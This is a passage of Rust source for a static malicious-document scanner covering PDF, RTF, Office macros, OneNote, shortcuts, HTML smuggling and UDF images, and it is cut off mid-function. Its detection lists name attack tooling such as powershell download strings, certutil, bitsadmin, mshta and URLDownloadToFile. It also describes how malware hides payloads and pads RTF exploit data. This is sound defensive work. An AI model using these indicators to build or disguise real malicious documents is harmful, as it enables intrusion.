//! Static exploit and macro checks for documents (PDF, legacy Office, RTF, OneNote), on the bytes only.
//! Returns "Document: <rule>" (threat) or "Suspicious document: <rule>".

const OLE: &[u8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1";
const ONENOTE: &[u8] = b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d";
// FileDataStoreObject GUID {BDE316E7-2665-4511-A4C4-8D4D0B7A9EAC}: an embedded file's data follows 36 bytes later
const ONE_FILE: &[u8] = b"\xe7\x16\xe3\xbd\x65\x26\x11\x45\xa4\xc4\x8d\x4d\x0b\x7a\x9e\xac";
const RUN_EXT: &[&str] = &[".exe", ".scr", ".hta", ".bat", ".cmd", ".js", ".jse", ".vbs", ".vbe", ".wsf", ".ps1", ".lnk"];
const AUTORUN: &[&str] = &["autoopen", "auto_open", "document_open", "workbook_open"];
const DANGER: &[&str] = &["shell", "urldownloadtofile", "createobject", "powershell", "xmlhttp"]; // "shell" covers WScript.Shell

pub const MACROS: &str = "Suspicious document: Office file with macros";
pub const AUTORUN_MACRO: &str = "Document: Auto-run macro runs commands";

fn find(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w.eq_ignore_ascii_case(needle))
}

fn has(hay: &[u8], needle: &str) -> bool {
    find(hay, needle.as_bytes()).is_some()
}

fn utf16(s: &str) -> Vec<u8> {
    s.bytes().flat_map(|b| [b, 0]).collect()
}

/// A file name ending in a runnable extension, as ASCII `(x.exe)` (PDF strings) or UTF-16 (OneNote properties).
fn names_program(data: &[u8], wide: bool) -> bool {
    RUN_EXT.iter().any(|e| {
        let n = if wide { utf16(e) } else { e.as_bytes().to_vec() };
        let step = if wide { 2 } else { 1 };
        let mut from = 0;
        while let Some(i) = find(&data[from..], &n) {
            let end = from + i + n.len();
            // the extension must end the name: ".js" but not ".json"
            if !data.get(end).is_some_and(|c| c.is_ascii_alphanumeric()) {
                return true;
            }
            from += i + step;
        }
        false
    })
}

// --- PDF -----------------------------------------------------------------------------

const PDF_KEYS: [&[u8]; 6] = [b"OpenAction", b"AA", b"JavaScript", b"JS", b"Launch", b"EmbeddedFile"];

/// Which of PDF_KEYS appear as names outside streams (with `#xx` escapes decoded, so /J#61vaScript counts),
/// and whether an uncompressed stream starts with an MZ header.
fn pdf_scan(data: &[u8]) -> ([bool; 6], bool) {
    let (mut seen, mut mz) = ([false; 6], false);
    let mut name = Vec::with_capacity(32);
    let hex = |c: Option<&u8>| c.and_then(|&c| (c as char).to_digit(16));
    let mut i = 0;
    while i < data.len() {
        // stream bodies are binary: skipping them avoids chance matches like "/JS " inside compressed data
        if data[i] == b's' && data[i..].starts_with(b"stream") && (i == 0 || !data[i - 1].is_ascii_alphabetic()) && matches!(data.get(i + 6), Some(b'\r' | b'\n')) {
            let body = i + 6 + if data[i + 6..].starts_with(b"\r\n") { 2 } else { 1 };
            mz |= data[body.min(data.len())..].starts_with(b"MZ");
            i = data[body.min(data.len())..].windows(9).position(|w| w == b"endstream").map_or(data.len(), |p| body + p + 9);
            continue;
        }
        if data[i] != b'/' {
            i += 1;
            continue;
        }
        i += 1;
        name.clear();
        while i < data.len() && !b" \t\r\n\x0c\0/()<>[]{}%".contains(&data[i]) && name.len() < 32 {
            if let (b'#', Some(a), Some(b)) = (data[i], hex(data.get(i + 1)), hex(data.get(i + 2))) {
                name.push((a * 16 + b) as u8);
                i += 3;
            } else {
                name.push(data[i]);
                i += 1;
            }
        }
        if let Some(k) = PDF_KEYS.iter().position(|k| *k == name.as_slice()) {
            seen[k] = true;
        }
    }
    (seen, mz)
}

const PDF_BUDGET: usize = 32 << 20; // inflated streams + embedded files of one PDF (zip-bomb guard)

pub fn is_pdf(data: &[u8]) -> bool {
    data[..data.len().min(1024)].windows(5).any(|w| w == b"%PDF-")
}

/// What a PDF's streams hold: ordinary FlateDecode streams inflated and joined (object streams hide /JavaScript
/// and /OpenAction there, and scripts live in them), and embedded files with their names.
pub struct Pdf {
    pub inflated: Vec<u8>,
    pub files: Vec<(String, Vec<u8>)>,
}

fn find_at(hay: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    hay.get(from..)?.windows(needle.len()).position(|w| w == needle).map(|i| from + i)
}

/// Inflates a zlib stream, keeping what decoded before an error (malformed streams are common in malware).
fn inflate(raw: &[u8], cap: usize) -> Vec<u8> {
    use std::io::Read;
    let (mut out, mut buf) = (vec![], [0u8; 16384]);
    let mut d = flate2::read::ZlibDecoder::new(raw);
    while out.len() < cap {
        match d.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => out.extend_from_slice(&buf[..n.min(cap - out.len())]),
        }
    }
    out
}

fn number_after(data: &[u8], at: usize) -> Option<u32> {
    let s: String = data.get(at..)?.iter().skip_while(|b| b.is_ascii_whitespace()).take_while(|b| b.is_ascii_digit()).map(|&b| b as char).collect();
    s.parse().ok()
}

/// `/F` as a whole key (not /Filter, /FlateDecode, /Fit).
fn key_f(data: &[u8], from: usize, to: usize) -> Option<usize> {
    let mut i = from;
    while let Some(at) = find_at(&data[..to.min(data.len())], b"/F", i) {
        if !data.get(at + 2).is_some_and(|c| c.is_ascii_alphanumeric()) {
            return Some(at + 2);
        }
        i = at + 2;
    }
    None
}

/// {object number of an embedded file stream: its file name}, from Filespecs `<</F(name) /EF<</F 12 0 R>>>>`.
fn filespec_names(data: &[u8]) -> std::collections::HashMap<u32, String> {
    let mut out = std::collections::HashMap::new();
    let mut i = 0;
    while let Some(ef) = find_at(data, b"/EF", i) {
        i = ef + 3;
        let Some(obj) = key_f(data, ef + 3, ef + 64).and_then(|f| number_after(data, f)) else { continue };
        // the name sits in the same dictionary, usually before /EF
        let from = ef.saturating_sub(512);
        let name = key_f(data, from, ef).map(|f| f + data[f..].iter().take_while(|b| b.is_ascii_whitespace()).count())
            .filter(|&f| data.get(f) == Some(&b'('))
            .map(|f| data[f + 1..].iter().take_while(|&&b| b != b')').take(200).filter(|b| b.is_ascii_graphic() || **b == b' ').map(|&b| b as char).collect::<String>());
        if let Some(n) = name.map(|n| n.rsplit(['/', '\\']).next().unwrap_or("").to_string()).filter(|n| !n.is_empty()) {
            out.insert(obj, n);
        }
    }
    out
}

pub fn pdf_parts(data: &[u8]) -> Pdf {
    let mut pdf = Pdf { inflated: vec![], files: vec![] };
    if !is_pdf(data) {
        return pdf;
    }
    let names = filespec_names(data);
    let (mut i, mut left, mut count) = (0, PDF_BUDGET, 0);
    while let Some(s) = find_at(data, b"stream", i) {
        i = s + 6;
        let body = match &data[s + 6..] {
            r if r.starts_with(b"\r\n") => s + 8,
            r if r.starts_with(b"\n") || r.starts_with(b"\r") => s + 7,
            _ => continue,
        };
        if s > 0 && data[s - 1].is_ascii_alphabetic() {
            continue; // "endstream"
        }
        let end = find_at(data, b"endstream", body).unwrap_or(data.len());
        let head = &data[s.saturating_sub(4096)..s];
        // the stream's own dictionary: after its "obj" and after any earlier stream's body
        let after_prev = head.windows(9).rposition(|w| w == b"endstream").map_or(0, |p| p + 9);
        let obj_at = head.windows(3).rposition(|w| w == b"obj").unwrap_or(0).max(after_prev);
        let dict = &head[obj_at..];
        let obj = String::from_utf8_lossy(&head[obj_at.saturating_sub(24)..obj_at]).split_whitespace().rev().nth(1).and_then(|n| n.parse::<u32>().ok());
        let has = |k: &[u8]| dict.windows(k.len()).any(|w| w == k);
        let flate = has(b"/FlateDecode") || [b"/Fl ", b"/Fl/", b"/Fl]"].iter().any(|k| has(*k));
        let raw = &data[body..end];
        if has(b"/EmbeddedFile") {
            let bytes = if flate { inflate(raw, left) } else { raw[..raw.len().min(left)].to_vec() };
            left -= bytes.len();
            let name = obj.and_then(|o| names.get(&o).cloned()).unwrap_or_else(|| format!("embedded{}.bin", pdf.files.len() + 1));
            pdf.files.push((name, bytes));
        } else if flate {
            let bytes = inflate(raw, left);
            left -= bytes.len();
            pdf.inflated.extend(bytes);
            pdf.inflated.push(b'\n');
        }
        i = end;
        count += 1;
        if left == 0 || count > 20000 {
            break;
        }
    }
    pdf
}

pub fn check_pdf(data: &[u8], parts: &Pdf) -> Vec<String> {
    let (raw, mz) = pdf_scan(data);
    let (inner, _) = pdf_scan(&parts.inflated);
    let [open, aa, js1, js2, launch, embedded] = std::array::from_fn(|k| raw[k] || inner[k]);
    let mz = mz || parts.files.iter().any(|f| f.1.starts_with(b"MZ"));
    let mut out = vec![];
    if (open || aa) && (js1 || js2) {
        out.push("Document: PDF runs JavaScript on open".into());
    }
    if launch {
        out.push("Document: PDF launches a program".into());
    }
    let named = parts.files.iter().any(|f| names_program(f.0.as_bytes(), false));
    if embedded && (mz || named || names_program(data, false)) {
        out.push("Suspicious document: PDF carries a program".into());
    }
    out
}

// --- Windows shortcuts (.lnk) ------------------------------------------------------------

const LNK: &[u8] = b"\x4c\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46";
const HOSTS: &[&str] = &["powershell", "pwsh", "cmd.exe", "mshta", "rundll32", "wscript", "cscript", "regsvr32", "certutil", "bitsadmin", "conhost"];

/// (target, arguments) of a shortcut (MS-SHLLINK). The target text also holds the readable names of the ID
/// list, the environment-variable block and LinkInfo's path, since malware uses whichever hides it best.
pub fn lnk_command(data: &[u8]) -> Option<(String, String)> {
    if !data.starts_with(LNK) {
        return None;
    }
    let u16at = |o: usize| data.get(o..o + 2).map(|b| u16::from_le_bytes([b[0], b[1]]) as usize);
    let u32at = |o: usize| data.get(o..o + 4).map(|b| u32::from_le_bytes(b.try_into().unwrap()) as usize);
    let printable = |b: &[u8]| -> String { b.iter().filter(|&&c| c != 0).map(|&c| if c.is_ascii_graphic() || c == b' ' { c as char } else { ' ' }).collect() };
    let flags = u32at(0x14)?;
    let (mut p, mut target) = (0x4c, String::new());
    if flags & 1 != 0 {
        let n = u16at(p)?;
        target += &printable(data.get(p + 2..p + 2 + n)?);
        p += 2 + n;
    }
    if flags & 2 != 0 {
        let n = u32at(p)?;
        let info = data.get(p..p + n)?;
        if let Some(base) = info.get(u32at(p + 0x10)?..) {
            target += " ";
            target += &printable(&base[..base.iter().position(|&b| b == 0).unwrap_or(base.len())]);
        }
        p += n;
    }
    let wide = flags & 0x80 != 0;
    let mut args = String::new();
    for bit in [0x4, 0x8, 0x10, 0x20, 0x40] {
        if flags & bit == 0 {
            continue;
        }
        let len = u16at(p)? * if wide { 2 } else { 1 };
        let raw = data.get(p + 2..p + 2 + len)?;
        let s = if wide { String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { printable(raw) };
        match bit {
            0x8 => target = format!("{target} {s}"),
            0x20 => args = s,
            _ => {}
        }
        p += 2 + len;
    }
    // EnvironmentVariableDataBlock (signature 0xA0000001): the target with %VARS%, ANSI then UTF-16
    if let Some(e) = data.get(p..).and_then(|x| x.windows(4).position(|w| w == b"\x01\0\0\xa0")) {
        target += " ";
        target += &printable(data.get(p + e + 4..(p + e + 4 + 260).min(data.len())).unwrap_or(&[]));
    }
    Some((target, args))
}

fn lnk(data: &[u8]) -> Vec<String> {
    let Some((target, args)) = lnk_command(data) else { return vec![] };
    let (t, a) = (target.to_lowercase(), format!(" {}", args.to_lowercase()));
    let mut out = vec![];
    if let Some(host) = HOSTS.iter().find(|h| t.contains(*h) || a.trim_start().starts_with(*h)) {
        let ps = host.starts_with('p');
        let encoded = (ps && [" -enc", " -e ", " -ec "].iter().any(|k| a.contains(k))) || a.contains("-encodedcommand") || a.contains("frombase64");
        let download = ["http://", "https://", "downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "start-bitstransfer", "net.webclient", "\\\\"].iter().any(|k| a.contains(k));
        if encoded || download {
            out.push(format!("Shortcut: runs {host} with {} arguments", if encoded { "encoded" } else { "download" }));
        } else if a.contains("hidden") || args.len() > 1024 {
            out.push(format!("Suspicious shortcut: runs {host} {}", if a.contains("hidden") { "in a hidden window" } else { "with padded arguments" }));
        }
    }
    out.extend(crate::script::check(format!("{target} {args}").as_bytes()));
    out
}

// --- OneNote embedded files -----------------------------------------------------------------

/// Embedded files of a OneNote section (FileDataStoreObject: GUID, u64 length, 12 bytes, data), named by what
/// they hold so the matching checks run on them.
fn onenote_files(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    let (mut out, mut from, mut left) = (vec![], 0, PDF_BUDGET);
    while let Some(at) = find_at(data, ONE_FILE, from) {
        from = at + 16;
        let Some(len) = data.get(at + 16..at + 24).map(|b| u64::from_le_bytes(b.try_into().unwrap()) as usize) else { break };
        let start = at + 36;
        let body = data.get(start..start.saturating_add(len.min(left)).min(data.len())).unwrap_or(&[]);
        if body.is_empty() {
            continue;
        }
        left -= body.len();
        out.push((format!("embedded{}.{}", out.len() + 1, guess_ext(body)), body.to_vec()));
        if left == 0 {
            break;
        }
    }
    out
}

/// An extension for a nameless embedded file, from what it holds, so the matching checks run on it.
pub(crate) fn guess_ext(body: &[u8]) -> &'static str {
    let l = String::from_utf8_lossy(&body[..body.len().min(4096)]).to_lowercase();
    let magic: [(&[u8], &str); 8] = [(b"MZ", "exe"), (b"PK\x03\x04", "zip"), (b"%PDF", "pdf"), (OLE, "doc"), (b"Rar!", "rar"),
                                     (b"7z\xbc\xaf\x27\x1c", "7z"), (LNK, "lnk"), (b"{\\rt", "rtf")];
    if let Some((_, e)) = magic.iter().find(|(m, _)| body.starts_with(m)) {
        e
    } else if body.get(0x8001..0x8006) == Some(b"CD001") || is_udf(body) {
        "iso"
    } else if l.contains("<hta:") || l.contains("<script") {
        "hta"
    } else if l.contains("@echo") || l.contains("cmd /c") {
        "bat"
    } else if l.contains("createobject") || l.contains("wscript") {
        "vbs"
    } else {
        "bin"
    }
}

/// Files inside a document or disk image, scanned like archive members, with the container's extension for
/// ClamAV's Container rules: OLE2 streams, PDF/OneNote/RTF attachments, payloads an HTML page smuggles, UDF files.
pub fn embedded(data: &[u8]) -> (&'static str, Vec<(String, Vec<u8>)>) {
    if is_ole(data) {
        (".ole", ole_streams(data))
    } else if is_pdf(data) {
        (".pdf", pdf_parts(data).files)
    } else if data.starts_with(ONENOTE) {
        (".one", onenote_files(data))
    } else if data.starts_with(b"{\\rt") {
        (".rtf", rtf_objects(data).0.into_iter().enumerate().filter_map(|(i, o)| ole1(&o, i + 1)).map(|o| (o.1, o.2)).collect())
    } else if is_udf(data) {
        (".udf", udf_files(data))
    } else {
        (".html", smuggled(data))
    }
}

// --- RTF objects ------------------------------------------------------------------------

/// Every `\objdata` blob hex-decoded as Word reads it: whitespace, control words and `{...}` groups inside the hex
/// are skipped. Also whether anything but whitespace had to be skipped (exploit kits pad the hex to dodge scanners).
fn rtf_objects(data: &[u8]) -> (Vec<Vec<u8>>, bool) {
    let (mut out, mut junk, mut from, mut left) = (vec![], false, 0, PDF_BUDGET);
    while let Some(at) = find_at(data, b"\\objdata", from) {
        let (mut i, mut bytes, mut half) = (at + 8, vec![], None::<u8>);
        while i < data.len() && bytes.len() < left {
            let c = data[i];
            match c {
                b'}' => break,
                b'{' => {
                    junk = true;
                    let mut depth = 0;
                    while i < data.len() {
                        depth += match data[i] { b'{' => 1, b'}' => -1, _ => 0 };
                        i += 1;
                        if depth == 0 { break }
                    }
                    continue;
                }
                b'\\' => {
                    // a control word (\par, \bin0, \'41...) or symbol: not part of the hex
                    junk = true;
                    i += 1;
                    let word = data[i..].iter().take_while(|b| b.is_ascii_alphabetic()).count();
                    i += word.max(1);
                    i += data[i.min(data.len())..].iter().take_while(|b| b.is_ascii_digit() || **b == b'-').count();
                    if data.get(i) == Some(&b' ') { i += 1 }
                    continue;
                }
                _ if c.is_ascii_whitespace() => {}
                _ => match (c as char).to_digit(16) {
                    Some(v) => match half.take() {
                        Some(h) => bytes.push(h << 4 | v as u8),
                        None => half = Some(v as u8),
                    },
                    None => junk = true,
                },
            }
            i += 1;
        }
        from = i;
        if !bytes.is_empty() {
            left -= bytes.len();
            out.push(bytes);
        }
        if left == 0 {
            break;
        }
    }
    (out, junk)
}

/// An OLE1 embedded object (MS-OLEDS ObjectHeader + NativeData): (class, member name, native data). A Package
/// object's native data is a file with its name; others are usually an OLE2 file.
fn ole1(b: &[u8], n: usize) -> Option<(String, String, Vec<u8>)> {
    let u32at = |o: usize| b.get(o..o + 4).map(|x| u32::from_le_bytes(x.try_into().unwrap()) as usize);
    let cstr = |o: usize, len: usize| b.get(o..o + len).map(|s| String::from_utf8_lossy(s).trim_end_matches('\0').to_string());
    if u32at(4)? != 2 {
        return None; // linked, not embedded
    }
    let mut p = 8;
    let class = cstr(p + 4, u32at(p)?)?;
    p += 4 + u32at(p)?;
    p += 4 + u32at(p)?; // topic
    p += 4 + u32at(p)?; // item
    let native = b.get(p + 4..(p + 4 + u32at(p)?).min(b.len()))?;
    if class.eq_ignore_ascii_case("package") {
        // u16 2, label\0, source path\0, u32 type, u32 len + temp path, u32 len + file data
        let z = |from: usize| native.get(from..)?.iter().position(|&c| c == 0).map(|i| from + i);
        let label_end = z(2)?;
        let label = String::from_utf8_lossy(&native[2..label_end]).to_string();
        let mut q = z(label_end + 1)? + 1 + 4;
        let at = |q: usize| native.get(q..q + 4).map(|x| u32::from_le_bytes(x.try_into().unwrap()) as usize);
        q += 4 + at(q)?;
        let file = native.get(q + 4..(q + 4 + at(q)?).min(native.len()))?;
        let name = label.rsplit(['\\', '/']).next().filter(|s| !s.is_empty()).map_or_else(|| format!("object{n}.bin"), String::from);
        return Some((class, name, file.to_vec()));
    }
    Some((class.clone(), format!("object{n}.{}", guess_ext(native)), native.to_vec()))
}

fn rtf(data: &[u8]) -> Vec<String> {
    let obj = has(data, "\\objdata");
    let (objects, junk) = rtf_objects(data);
    let parsed: Vec<_> = objects.iter().enumerate().filter_map(|(i, o)| ole1(o, i + 1)).collect();
    let eq = ["equation.3", "equation native", "4571756174696f6e2e33", "4571756174696f6e204e6174697665"];
    // the Equation object's class, or its "Equation Native" stream inside the decoded OLE2 data
    let equation = parsed.iter().any(|o| o.0.to_lowercase().starts_with("equation")
        || (is_ole(&o.2) && ole_streams(&o.2).iter().any(|s| s.0.eq_ignore_ascii_case("equation native"))));
    let mut out = vec![];
    if obj && (equation || eq.iter().any(|e| has(data, e))) {
        out.push("Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)".into());
    } else if obj && has(data, "\\objupdate") {
        out.push("Suspicious document: RTF object updates itself on open".into());
    }
    if parsed.iter().any(|o| o.0.eq_ignore_ascii_case("package") && names_program(o.1.as_bytes(), false)) {
        out.push("Suspicious document: RTF carries a program (OLE package)".into());
    }
    if junk {
        out.push("Suspicious document: RTF object data is obfuscated".into());
    }
    out
}

// --- HTML smuggling ---------------------------------------------------------------------

fn is_html(data: &[u8]) -> bool {
    let head = data[..data.len().min(1024)].to_ascii_lowercase();
    [&b"<!doctype html"[..], b"<html", b"<svg", b"<script", b"<head", b"<body", b"<?xml"].iter().any(|t| head.windows(t.len()).any(|w| w == *t))
}

/// Payloads an HTML/SVG page carries to hand over as a download (HTML smuggling): a page that builds a Blob or
/// data: URL and clicks a download link for it, with a base64 string or a byte array of 512+ bytes that isn't an
/// image or font. Concatenated string pieces ("TVqQ" + "AAMA") are joined first.
fn smuggled(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    if !is_html(data) || data.len() > 16 << 20 {
        return vec![];
    }
    let text = String::from_utf8_lossy(data);
    let lower = text.to_lowercase();
    let saves = lower.contains("mssaveoropenblob") || (lower.contains("download") && lower.contains(".click("));
    let builds = lower.contains("new blob") || lower.contains("createobjecturl") || lower.contains("data:application/");
    if !(saves && builds) {
        return vec![];
    }
    let mut joined = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '"' || c == '\'' || c == '`' {
            // `" + "` or `" +\n "`: drop it, so the pieces form one run
            let rest: String = chars.clone().take(16).collect();
            let t = rest.trim_start();
            if let Some(after) = t.strip_prefix('+') && after.trim_start().starts_with(['"', '\'', '`']) {
                let skip = rest.len() - after.trim_start().len() + 1;
                for _ in 0..rest[..skip].chars().count() { chars.next(); }
                continue;
            }
        }
        joined.push(c);
    }
    let image = |b: &[u8]| [&b"\x89PNG"[..], b"\xff\xd8\xff", b"GIF8", b"<svg", b"wOF", b"\0\x01\0\0", b"OTTO", b"RIFF", b"<?xml"].iter().any(|m| b.starts_with(m));
    let mut found: Vec<Vec<u8>> = joined.split(|c: char| !(c.is_ascii_alphanumeric() || "+/=".contains(c))).filter(|r| r.len() >= 684)
        .filter_map(crate::script::base64).collect();
    // byte arrays: new Uint8Array([77,90,144,...])
    for part in lower.split('[').skip(1) {
        let list = part.split(']').next().unwrap_or("");
        let bytes: Option<Vec<u8>> = list.split(',').map(|n| n.trim().parse::<u8>().ok()).collect();
        if let Some(b) = bytes.filter(|b| b.len() >= 512) { found.push(b) }
    }
    let mut left = PDF_BUDGET;
    let mut out = vec![];
    for b in found.into_iter().filter(|b| b.len() >= 512 && !image(b)).take(20) {
        if b.len() > left { break }
        left -= b.len();
        out.push((format!("smuggled{}.{}", out.len() + 1, guess_ext(&b)), b));
    }
    out
}

fn smuggling(data: &[u8]) -> Vec<String> {
    let files = smuggled(data);
    if files.is_empty() {
        vec![]
    } else if let Some(f) = files.iter().find(|f| !f.0.ends_with(".bin") && !f.0.ends_with(".pdf")) {
        vec![format!("Document: HTML smuggling drops a file ({})", ext_part(&f.0))]
    } else {
        vec!["Suspicious document: HTML page builds a download from embedded data".into()]
    }
}

fn ext_part(name: &str) -> &str {
    name.rsplit('.').next().unwrap_or("")
}

// --- UDF disk images --------------------------------------------------------------------

const UDF_SECTOR: usize = 2048;

/// A UDF-only image (an NSR descriptor, no ISO9660 CD001): Windows mounts these, bsdtar can't read them.
pub fn is_udf(data: &[u8]) -> bool {
    let ids: Vec<&[u8]> = (16..32).filter_map(|s| data.get(s * UDF_SECTOR + 1..s * UDF_SECTOR + 6)).collect();
    ids.iter().any(|i| *i == b"NSR02" || *i == b"NSR03") && !ids.iter().any(|i| *i == b"CD001")
}

/// Files of a UDF image (ECMA-167), folders four deep, 2000 files and PDF_BUDGET bytes at most.
fn udf_files(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    let sec = |n: usize| n.checked_mul(UDF_SECTOR).and_then(|o| data.get(o..o + UDF_SECTOR));
    let u16at = |b: &[u8], o: usize| b.get(o..o + 2).map_or(0, |x| u16::from_le_bytes([x[0], x[1]]) as usize);
    let u32at = |b: &[u8], o: usize| b.get(o..o + 4).map_or(0, |x| u32::from_le_bytes(x.try_into().unwrap()) as usize);
    let mut out = vec![];
    let Some(avdp) = sec(256).filter(|b| u16at(b, 0) == 2) else { return out };
    let (mut part, mut fsd) = (None, None);
    let loc = u32at(avdp, 20);
    for s in loc..loc + (u32at(avdp, 16) / UDF_SECTOR).min(64) {
        let Some(b) = sec(s) else { break };
        match u16at(b, 0) {
            5 => part = Some(u32at(b, 188)),
            6 => fsd = Some(u32at(b, 252)),
            8 => break,
            _ => {}
        }
    }
    let (Some(part), Some(fsd)) = (part, fsd) else { return out };
    let block = |lbn: usize| sec(part + lbn);
    let Some(root) = block(fsd).filter(|b| u16at(b, 0) == 256).map(|b| u32at(b, 404)) else { return out };
    // (is a folder, content) of the File Entry at `lbn`
    let entry = |lbn: usize, cap: usize| -> Option<(bool, Vec<u8>)> {
        let b = block(lbn)?;
        let (l_ea, base) = match u16at(b, 0) { 261 => (168, 176), 266 => (208, 216), _ => return None };
        let size = (u32at(b, 56) | u32at(b, 60) << 32).min(cap);
        let ads = b.get(base + u32at(b, l_ea)..base + u32at(b, l_ea) + u32at(b, l_ea + 4))?;
        let mut v = vec![];
        match u16at(b, 34) & 7 {
            3 => v.extend_from_slice(ads),
            t @ (0 | 1) => {
                for ad in ads.chunks_exact(if t == 0 { 8 } else { 16 }) {
                    let (len, pos) = (u32at(ad, 0) & 0x3fff_ffff, u32at(ad, 4));
                    if let Some(x) = (part + pos).checked_mul(UDF_SECTOR).and_then(|o| data.get(o..(o + len).min(data.len()))) {
                        v.extend_from_slice(x);
                    }
                    if v.len() >= size { break }
                }
            }
            _ => return None,
        }
        v.truncate(size);
        Some((b[27] == 4, v))
    };
    let mut left = PDF_BUDGET;
    let mut todo = vec![(root, String::new(), 0)];
    while let Some((lbn, prefix, depth)) = todo.pop() {
        let Some((true, dir)) = entry(lbn, 1 << 20) else { continue };
        let mut p = 0;
        while p + 38 <= dir.len() && u16at(&dir, p) == 257 {
            let (flags, l_fi, icb, l_iu) = (dir[p + 18], dir[p + 19] as usize, u32at(&dir, p + 24), u16at(&dir, p + 36));
            let raw = dir.get(p + 38 + l_iu..p + 38 + l_iu + l_fi).unwrap_or(&[]);
            let name: String = match raw.first() {
                Some(16) => String::from_utf16_lossy(&raw[1..].chunks_exact(2).map(|c| u16::from_be_bytes([c[0], c[1]])).collect::<Vec<_>>()),
                Some(_) => raw[1..].iter().map(|&c| c as char).collect(),
                None => String::new(),
            };
            p += (38 + l_iu + l_fi + 3) & !3;
            if flags & 0x0c != 0 || name.is_empty() || name.contains(['/', '\\']) {
                continue; // parent link, deleted entry
            }
            if flags & 2 != 0 {
                if depth < 4 { todo.push((icb, format!("{prefix}{name}/"), depth + 1)) }
            } else if let Some((false, body)) = entry(icb, left) {
                left -= body.len();
                out.push((format!("{prefix}{name}"), body));
                if left == 0 || out.len() >= 2000 {
                    return out;
                }
            }
        }
    }
    out
}

// --- Excel 4.0 macro sheets in xlsm/xlsb ------------------------------------------------

/// ptgFuncVar (0x22/0x42/0x62, argc, function) calling EXEC (110), CALL (150) or REGISTER (149).
fn xlm_calls(b: &[u8]) -> bool {
    b.windows(4).any(|w| matches!(w[0], 0x22 | 0x42 | 0x62) && [110, 150, 149].contains(&(u16::from_le_bytes([w[2], w[3]]) & 0x7fff)))
}

/// A macro sheet part (xl/macrosheets/*.xml, or *.bin in an xlsb) that runs commands or downloads.
pub fn xlm_part_runs(part: &[u8]) -> bool {
    let t = String::from_utf8_lossy(part).to_lowercase();
    ["exec(", "call(", "register(", "urldownloadtofile"].iter().any(|k| t.contains(k)) || (!t.contains("<?xml") && xlm_calls(part))
}

// --- Office macros -------------------------------------------------------------------

/// MS-OVBA decompression of one compressed container (VBA module source). Stops at the first bad chunk, so a
/// container cut off by the OLE sector layout still yields its first part.
fn ovba(data: &[u8]) -> Vec<u8> {
    let mut out = vec![];
    if data.first() != Some(&1) {
        return out;
    }
    let mut p = 1;
    while p + 2 <= data.len() && out.len() < 1 << 20 {
        let h = u16::from_le_bytes([data[p], data[p + 1]]) as usize;
        if (h >> 12) & 7 != 3 {
            break;
        }
        let end = (p + (h & 0xfff) + 3).min(data.len());
        p += 2;
        let start = out.len();
        if h & 0x8000 == 0 {
            out.extend_from_slice(&data[p..(p + 4096).min(data.len())]);
            p += 4096;
            continue;
        }
        while p < end {
            let flags = data[p];
            p += 1;
            for bit in 0..8 {
                if p >= end {
                    break;
                }
                if flags >> bit & 1 == 0 {
                    out.push(data[p]);
                    p += 1;
                    continue;
                }
                let Some(t) = data.get(p..p + 2).map(|b| u16::from_le_bytes([b[0], b[1]]) as usize) else { return out };
                p += 2;
                let d = out.len() - start;
                let mut bits = 4;
                while (1 << bits) < d && bits < 12 {
                    bits += 1;
                }
                let (len, off) = ((t & (0xffff >> bits)) + 3, (t >> (16 - bits)) + 1);
                if off > d {
                    return out; // corrupt
                }
                for _ in 0..len {
                    out.push(out[out.len() - off]);
                }
            }
        }
        p = end;
    }
    out
}

pub fn is_ole(data: &[u8]) -> bool {
    data.starts_with(OLE)
}

/// A stream name: MSI tables store theirs packed two characters per UTF-16 unit (0x3800..0x4840).
fn ole_name(units: &[u16]) -> String {
    const T: &[u8; 64] = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._";
    let mut s = String::new();
    for &c in units {
        match c {
            0x3800..0x4800 => { s.push(T[(c - 0x3800) as usize & 63] as char); s.push(T[((c - 0x3800) >> 6) as usize & 63] as char) }
            0x4800..0x4840 => s.push(T[(c - 0x4800) as usize] as char),
            0x4840 => s.push('!'),
            0..0x20 | 0x2f | 0x5c => {} // \x05SummaryInformation, \x01CompObj; no path separators
            _ => s.extend(char::from_u32(c as u32)),
        }
    }
    s
}

/// Every stream of an OLE2 compound file (MS-CFB): legacy Office, .msi, Outlook .msg, OLE objects inside OOXML.
/// At most 2000 streams and PDF_BUDGET bytes in all; sector chains are cut at the FAT's length, so loops end.
pub fn ole_streams(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    const END: u32 = 0xffff_fffa; // and above: free / end of chain / FAT / DIFAT markers
    let mut out = vec![];
    let u16at = |o: usize| data.get(o..o + 2).map_or(0, |b| u16::from_le_bytes([b[0], b[1]]) as u32);
    let u32at = |b: &[u8], o: usize| b.get(o..o + 4).map_or(u32::MAX, |b| u32::from_le_bytes(b.try_into().unwrap()));
    let shift = u16at(0x1e);
    if !is_ole(data) || !(9..=12).contains(&shift) {
        return out;
    }
    let ss = 1usize << shift;
    let sector = |s: u32| (s as usize + 1).checked_mul(ss).and_then(|o| data.get(o..o + ss));
    let mut fat_secs: Vec<u32> = (0..109).map(|i| u32at(data, 0x4c + i * 4)).filter(|&s| s < END).collect();
    let (mut d, mut hops) = (u32at(data, 0x44), 0);
    while d < END && hops < 10_000 {
        let Some(sec) = sector(d) else { break };
        fat_secs.extend((0..ss / 4 - 1).map(|i| u32at(sec, i * 4)).filter(|&s| s < END));
        d = u32at(sec, ss - 4);
        hops += 1;
    }
    let fat: Vec<u32> = fat_secs.iter().filter_map(|&s| sector(s)).flat_map(|sec| sec.chunks_exact(4).map(|c| u32::from_le_bytes(c.try_into().unwrap()))).collect();
    let chain = |start: u32, cap: usize| {
